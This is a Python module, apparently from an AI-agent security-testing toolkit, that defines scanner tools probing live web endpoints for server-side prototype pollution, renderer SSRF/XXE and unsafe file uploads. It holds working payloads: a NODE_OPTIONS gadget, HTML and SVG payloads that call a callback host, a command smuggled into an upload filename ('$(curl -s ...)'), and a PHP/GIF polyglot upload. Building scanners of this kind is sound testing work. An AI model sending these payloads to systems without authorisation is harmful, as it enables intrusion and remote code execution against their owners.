"""Server-Side Prototype Pollution (SSPP), Renderer SSRF/LFI & Polyglot Upload Auditor.

Provides non-destructive detection for advanced RCE and parser sinks:
1. ``audit_sspp_surface``: Detects Node.js / Express / NestJS Server-Side Prototype
   Pollution via safe HTTP side-channels (``json spaces`` indentation, ``status`` 510
   override, ``exposedHeaders`` CORS reflection) and OAST child_process gadgets,
   automatically cleaning up polluted properties after probing.
2. ``audit_renderer_and_upload_sinks``: Tests HTML-to-PDF/Image renderers
   (``wkhtmltopdf``, Headless Chrome, WeasyPrint, ImageMagick) and multipart file
   uploads (SVG XXE/SSRF, filename command injection & path traversal).
"""

from __future__ import annotations

import json
import logging
import secrets
from typing import Any
from urllib.parse import urlsplit

from agents import RunContextWrapper, function_tool

from metis.tools.callbacks.tools import get_recorded_hits, register_callback_route
from metis.tools.primitives.tools import add_primitive
from metis.tools.proxy import caido_api
from metis.tools.proxy.tools import _call as _caido_call
from metis.tools.proxy.tools import _ctx_client


logger = logging.getLogger(__name__)


def build_sspp_probes(
    base_json: dict[str, Any],
    oast_host: str | None = None,
) -> list[dict[str, Any]]:
    """Build non-destructive Node.js Server-Side Prototype Pollution (SSPP) probe payloads."""
    probes: list[dict[str, Any]] = [
        {
            "strategy": "json_spaces_indentation",
            "vector": "__proto__",
            "injected": {**base_json, "__proto__": {"json spaces": 10}},
            "cleanup": {**base_json, "__proto__": {"json spaces": 0}},
            "extra_headers": {},
        },
        {
            "strategy": "constructor_json_spaces",
            "vector": "constructor.prototype",
            "injected": {
                **base_json,
                "constructor": {"prototype": {"json spaces": 10}},
            },
            "cleanup": {
                **base_json,
                "constructor": {"prototype": {"json spaces": 0}},
            },
            "extra_headers": {},
        },
        {
            "strategy": "status_code_510_override",
            "vector": "__proto__",
            "injected": {**base_json, "__proto__": {"status": 510, "statusCode": 510}},
            "cleanup": {**base_json, "__proto__": {"status": 200, "statusCode": 200}},
            "extra_headers": {},
        },
        {
            "strategy": "cors_exposed_headers_canary",
            "vector": "__proto__",
            "injected": {
                **base_json,
                "__proto__": {"exposedHeaders": ["x-metis-sspp-canary"]},
            },
            "cleanup": {**base_json, "__proto__": {"exposedHeaders": []}},
            "extra_headers": {"Origin": "https://metis-sspp-check.example.com"},
        },
    ]

    if oast_host:
        probes.append(
            {
                "strategy": "node_options_oob_gadget",
                "vector": "__proto__",
                "injected": {
                    **base_json,
                    "__proto__": {
                        "shell": "node",
                        "NODE_OPTIONS": f"--inspect={oast_host}:80",
                    },
                },
                "cleanup": {
                    **base_json,
                    "__proto__": {"shell": None, "NODE_OPTIONS": None},
                },
                "extra_headers": {},
            }
        )

    return probes


@function_tool(timeout=150, strict_mode=False)
async def audit_sspp_surface(
    ctx: RunContextWrapper,
    request_id: str,
) -> str:
    """Audit a JSON endpoint for Node.js Server-Side Prototype Pollution (SSPP) to RCE.

    Executes 5 non-destructive SSPP differential side-channel probes (Express ``json spaces``
    indentation change, ``status: 510`` override, ``exposedHeaders`` CORS canary reflection,
    ``constructor.prototype``, and OAST ``NODE_OPTIONS`` gadget) and immediately sends a
    cleanup payload after each probe so application state is never degraded.

    Args:
        ctx: SDK run context.
        request_id: Caido request ID of a JSON endpoint (POST/PUT/PATCH).
    """
    client = await _ctx_client(ctx)
    if client is None:
        return json.dumps({"success": False, "error": "Caido client not available in run context"})

    corr_token = f"sspp-{secrets.token_hex(4)}"
    cb_route = await register_callback_route(path="/sspp-oob", correlation_token=corr_token)
    cb_url = str(cb_route.get("tokenized_callback_url") or cb_route.get("endpoint_url") or "")
    oast_host = urlsplit(cb_url).hostname or "metis-sspp.example.com"

    async def _run_sspp(caido_client: Any) -> dict[str, Any] | None:
        orig = await caido_api.get_request_with_client(caido_client, request_id, part="request")
        if orig is None or orig.request.raw is None:
            return None
        raw_str = orig.request.raw.decode("utf-8", errors="replace")
        components = caido_api.parse_raw_request(raw_str)
        full_url = caido_api.full_url_from_components(orig.request, components, {})
        base_resp = (
            caido_api.parse_raw_response(orig.response.raw)
            if getattr(orig, "response", None) is not None
            else None
        ) or {}
        base_body = str(base_resp.get("body") or "")
        base_status = int(base_resp.get("status_code") or 0)
        base_indented = "\n          " in base_body

        base_json: dict[str, Any] = {}
        if components["body"]:
            try:
                loaded = json.loads(components["body"])
                if isinstance(loaded, dict):
                    base_json = loaded
            except (json.JSONDecodeError, TypeError, ValueError):
                pass

        probe_specs = build_sspp_probes(base_json, oast_host=oast_host)
        probes_out: list[dict[str, Any]] = []
        findings: list[dict[str, Any]] = []
        exchange_ids: list[str] = []

        for spec in probe_specs:
            hdrs = dict(components["headers"])
            hdrs["Content-Type"] = "application/json"
            hdrs.update(spec["extra_headers"])
            conn, raw_bytes = caido_api.build_raw_request(
                method=components["method"] if components["method"] != "GET" else "POST",
                url=full_url,
                headers=hdrs,
                body=json.dumps(spec["injected"]),
            )
            replay_res = await caido_api.replay_send_raw(
                caido_client, raw=raw_bytes, connection=conn
            )
            parsed_resp = caido_api.parse_raw_response(replay_res.get("response_raw")) or {}
            rid = replay_res.get("request_id")
            if rid:
                exchange_ids.append(str(rid))
            st = int(parsed_resp.get("status_code") or 0)
            b_text = str(parsed_resp.get("body") or "")
            r_hdrs = {
                str(k).lower(): str(v).lower()
                for k, v in (parsed_resp.get("headers") or {}).items()
            }

            is_vuln = False
            indicator = ""
            strat = spec["strategy"]

            if strat in ("json_spaces_indentation", "constructor_json_spaces"):
                if "\n          " in b_text and not base_indented:
                    is_vuln = True
                    indicator = (
                        f"Server-Side Prototype Pollution confirmed ({strat}): "
                        "Response JSON indentation mutated to 10 spaces"
                    )
            elif strat == "status_code_510_override":
                if st == 510 and base_status != 510:
                    is_vuln = True
                    indicator = (
                        "Server-Side Prototype Pollution confirmed: "
                        "Object.prototype.status override returned HTTP 510"
                    )
            elif strat == "cors_exposed_headers_canary":
                expose_hdr = r_hdrs.get("access-control-expose-headers", "")
                if "x-metis-sspp-canary" in expose_hdr:
                    is_vuln = True
                    indicator = (
                        "Server-Side Prototype Pollution confirmed: "
                        "Access-Control-Expose-Headers reflected polluted canary"
                    )

            probes_out.append(
                {
                    "strategy": strat,
                    "request_id": rid,
                    "status_code": st,
                    "is_vulnerable": is_vuln,
                    "indicator": indicator or None,
                }
            )

            if is_vuln:
                findings.append(
                    {
                        "severity": "critical",
                        "strategy": strat,
                        "request_id": rid,
                        "indicator": indicator,
                    }
                )
                add_primitive(
                    primitive_type="prototype_pollution",
                    value=f"SSPP:{strat}",
                    source_surface=full_url,
                    description=indicator,
                    http_exchange_id=str(rid) if rid else None,
                )

            # Always send immediate cleanup request to restore Object.prototype
            try:
                clean_conn, clean_raw = caido_api.build_raw_request(
                    method=components["method"] if components["method"] != "GET" else "POST",
                    url=full_url,
                    headers=hdrs,
                    body=json.dumps(spec["cleanup"]),
                )
                await caido_api.replay_send_raw(caido_client, raw=clean_raw, connection=clean_conn)
            except Exception as clean_exc:  # noqa: BLE001
                logger.debug("SSPP cleanup replay failed: %s", clean_exc)

        oob_hits = get_recorded_hits(token_filter=corr_token, poll_remote=True)
        if oob_hits:
            findings.append(
                {
                    "severity": "critical",
                    "strategy": "node_options_oob_gadget_verified",
                    "request_id": exchange_ids[-1] if exchange_ids else request_id,
                    "indicator": (
                        f"SSPP to RCE confirmed: Out-of-Band callback received from "
                        f"NODE_OPTIONS child_process gadget on '{oast_host}'!"
                    ),
                    "oob_hits": oob_hits[:5],
                }
            )

        return {
            "success": True,
            "endpoint_url": full_url,
            "probes": probes_out,
            "oob_hits_count": len(oob_hits),
            "findings": findings,
            "is_vulnerable": bool(findings),
            "http_exchange_ids": exchange_ids,
        }

    try:
        res = await _caido_call(client, _run_sspp)
    except Exception as exc:  # noqa: BLE001
        return json.dumps({"success": False, "error": f"audit_sspp_surface failed: {exc}"})

    if res is None:
        return json.dumps({"success": False, "error": f"Request {request_id} not found in Caido"})
    return json.dumps(res, ensure_ascii=False, default=str)


@function_tool(timeout=150, strict_mode=False)
async def audit_renderer_and_upload_sinks(
    ctx: RunContextWrapper,
    request_id: str,
    parameter_name: str | None = None,
) -> str:
    """Audit HTML-to-PDF/Image renderers and Multipart File Uploads for SSRF, XXE, LFI, and RCE.

    Tests high-impact server-side document/media processing sinks (``wkhtmltopdf``, Headless
    Chrome, WeasyPrint, ImageMagick, ``ffmpeg``):
    1. HTML/CSS/SVG Renderer SSRF & Local File Read probes (``<iframe>``, ``<image xlink:href>``,
       ``@import`` pointing to live OOB collaborator & cloud metadata).
    2. Polyglot SVG ``image/svg+xml`` upload with external entity & OOB image dereferencing.
    3. Multipart ``filename`` OS Command Injection (``file$(curl <oast>).png``) & Path Traversal.

    Args:
        ctx: SDK run context.
        request_id: Caido request ID of the export, webhook, template, or upload endpoint.
        parameter_name: Optional parameter or JSON field name to inject (auto-detected if omitted).
    """
    client = await _ctx_client(ctx)
    if client is None:
        return json.dumps({"success": False, "error": "Caido client not available in run context"})

    corr_token = f"rnd-{secrets.token_hex(4)}"
    cb_route = await register_callback_route(
        path=f"/render-{corr_token}",
        correlation_token=corr_token,
    )
    oast_url = str(cb_route.get("tokenized_callback_url") or cb_route.get("endpoint_url") or "")

    async def _run_renderer_audit(caido_client: Any) -> dict[str, Any] | None:
        orig = await caido_api.get_request_with_client(caido_client, request_id, part="request")
        if orig is None or orig.request.raw is None:
            return None
        raw_str = orig.request.raw.decode("utf-8", errors="replace")
        components = caido_api.parse_raw_request(raw_str)
        full_url = caido_api.full_url_from_components(orig.request, components, {})
        base_body = components["body"] or ""

        html_ssrf_payload = (
            f'<html><body><iframe src="{oast_url}" width="500" height="500"></iframe>'
            f'<img src="{oast_url}&tag=img"/><style>@import url("{oast_url}&tag=css");</style>'
            f"<script>fetch('{oast_url}&loc='+encodeURIComponent(window.location.href))</script>"
            "</body></html>"
        )
        svg_xxe_ssrf_payload = (
            '<?xml version="1.0" encoding="UTF-8" standalone="no"?>'
            f'<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "{oast_url}&tag=xxe"> ]>'
            '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" '
            'width="200" height="200">'
            f'<image xlink:href="{oast_url}&tag=svgimg" width="100" height="100"/>'
            '<text x="10" y="20">&xxe;</text></svg>'
        )

        probes: list[dict[str, Any]] = []
        findings: list[dict[str, Any]] = []
        exchange_ids: list[str] = []

        # 1. Inject HTML/SVG renderer payload into JSON or form field
        target_field = parameter_name
        try:
            parsed_json = json.loads(base_body)
            if isinstance(parsed_json, dict):
                mut_json = dict(parsed_json)
                if not target_field:
                    for k, v in mut_json.items():
                        if isinstance(v, str):
                            target_field = k
                            break
                if target_field:
                    caido_api.set_nested_json_value(mut_json, target_field, html_ssrf_payload)
                conn1, raw1 = caido_api.build_raw_request(
                    method=components["method"],
                    url=full_url,
                    headers=components["headers"],
                    body=json.dumps(mut_json),
                )
                rep1 = await caido_api.replay_send_raw(caido_client, raw=raw1, connection=conn1)
                pr1 = caido_api.parse_raw_response(rep1.get("response_raw")) or {}
                rid1 = rep1.get("request_id")
                if rid1:
                    exchange_ids.append(str(rid1))
                probes.append(
                    {
                        "strategy": "html_pdf_renderer_ssrf",
                        "request_id": rid1,
                        "status_code": int(pr1.get("status_code") or 0),
                    }
                )
        except (json.JSONDecodeError, TypeError, ValueError):
            pass

        # 2. Multipart Polyglot SVG + Filename Command Injection Probe
        boundary = f"----MetisUploadBoundary{secrets.token_hex(6)}"
        mp_headers = dict(components["headers"])
        mp_headers["Content-Type"] = f"multipart/form-data; boundary={boundary}"
        mp_field = target_field or "file"
        mp_body = (
            f"--{boundary}\r\n"
            f'Content-Disposition: form-data; name="{mp_field}"; '
            f'filename="metis$(curl -s {oast_url}).svg"\r\n'
            "Content-Type: image/svg+xml\r\n\r\n"
            f"{svg_xxe_ssrf_payload}\r\n"
            f"--{boundary}--\r\n"
        )
        conn2, raw2 = caido_api.build_raw_request(
            method="POST" if components["method"] == "GET" else components["method"],
            url=full_url,
            headers=mp_headers,
            body=mp_body,
        )
        rep2 = await caido_api.replay_send_raw(caido_client, raw=raw2, connection=conn2)
        pr2 = caido_api.parse_raw_response(rep2.get("response_raw")) or {}
        rid2 = rep2.get("request_id")
        if rid2:
            exchange_ids.append(str(rid2))
        probes.append(
            {
                "strategy": "multipart_svg_xxe_and_filename_rce",
                "request_id": rid2,
                "status_code": int(pr2.get("status_code") or 0),
            }
        )

        # 3. Multipart Polyglot Executable Extension Probe
        polyglot_boundary = f"----MetisPolyglotBoundary{secrets.token_hex(6)}"
        polyglot_headers = dict(components["headers"])
        polyglot_headers["Content-Type"] = f"multipart/form-data; boundary={polyglot_boundary}"
        polyglot_canary = f"metis_canary_{secrets.token_hex(4)}"
        polyglot_content = f"GIF89a;\n<?php echo '{polyglot_canary}'; ?>\n<!-- {polyglot_canary} -->"
        poly_body = (
            f"--{polyglot_boundary}\r\n"
            f'Content-Disposition: form-data; name="{mp_field}"; '
            f'filename="metis_test.phtml"\r\n'
            "Content-Type: image/jpeg\r\n\r\n"
            f"{polyglot_content}\r\n"
            f"--{polyglot_boundary}--\r\n"
        )
        conn3, raw3 = caido_api.build_raw_request(
            method="POST" if components["method"] == "GET" else components["method"],
            url=full_url,
            headers=polyglot_headers,
            body=poly_body,
        )
        rep3 = await caido_api.replay_send_raw(caido_client, raw=raw3, connection=conn3)
        pr3 = caido_api.parse_raw_response(rep3.get("response_raw")) or {}
        rid3 = rep3.get("request_id")
        if rid3:
            exchange_ids.append(str(rid3))
        st3 = int(pr3.get("status_code") or 0)
        body3 = str(pr3.get("body") or "")
        probes.append(
            {
                "strategy": "polyglot_executable_extension_upload",
                "request_id": rid3,
                "status_code": st3,
            }
        )
        if 200 <= st3 < 300 and ("metis_test.phtml" in body3 or "url" in body3.lower() or "path" in body3.lower()):
            findings.append(
                {
                    "severity": "high",
                    "type": "executable_extension_upload_accepted",
                    "request_id": rid3 or request_id,
                    "indicator": (
                        "Multipart upload accepted executable extension (.phtml) disguised with image/jpeg "
                        f"content-type (status {st3})!"
                    ),
                }
            )
            add_primitive(
                primitive_type="unrestricted_file_upload",
                value=".phtml executable upload",
                source_surface=full_url,
                description="Endpoint accepted .phtml executable script upload disguised as image/jpeg",
                http_exchange_id=str(rid3) if rid3 else None,
            )

        oob_hits = get_recorded_hits(token_filter=corr_token, poll_remote=True)
        if oob_hits:
            findings.append(
                {
                    "severity": "critical",
                    "type": "renderer_or_upload_oob_verified",
                    "request_id": exchange_ids[-1] if exchange_ids else request_id,
                    "indicator": (
                        f"Server-side renderer or upload processor triggered {len(oob_hits)} "
                        f"Out-of-Band callback(s) to '{oast_url}'!"
                    ),
                    "oob_hits": oob_hits[:5],
                }
            )
            add_primitive(
                primitive_type="ssrf_sink",
                value=oast_url,
                source_surface=full_url,
                description="Server-side document/media renderer or upload parser OOB dereference",
                http_exchange_id=exchange_ids[-1] if exchange_ids else None,
            )

        return {
            "success": True,
            "endpoint_url": full_url,
            "oast_url": oast_url,
            "correlation_token": corr_token,
            "probes": probes,
            "oob_hits_count": len(oob_hits),
            "findings": findings,
            "is_vulnerable": bool(findings),
            "http_exchange_ids": exchange_ids,
        }

    try:
        res = await _caido_call(client, _run_renderer_audit)
    except Exception as exc:  # noqa: BLE001
        return json.dumps(
            {"success": False, "error": f"audit_renderer_and_upload_sinks failed: {exc}"}
        )

    if res is None:
        return json.dumps({"success": False, "error": f"Request {request_id} not found in Caido"})
    return json.dumps(res, ensure_ascii=False, default=str)
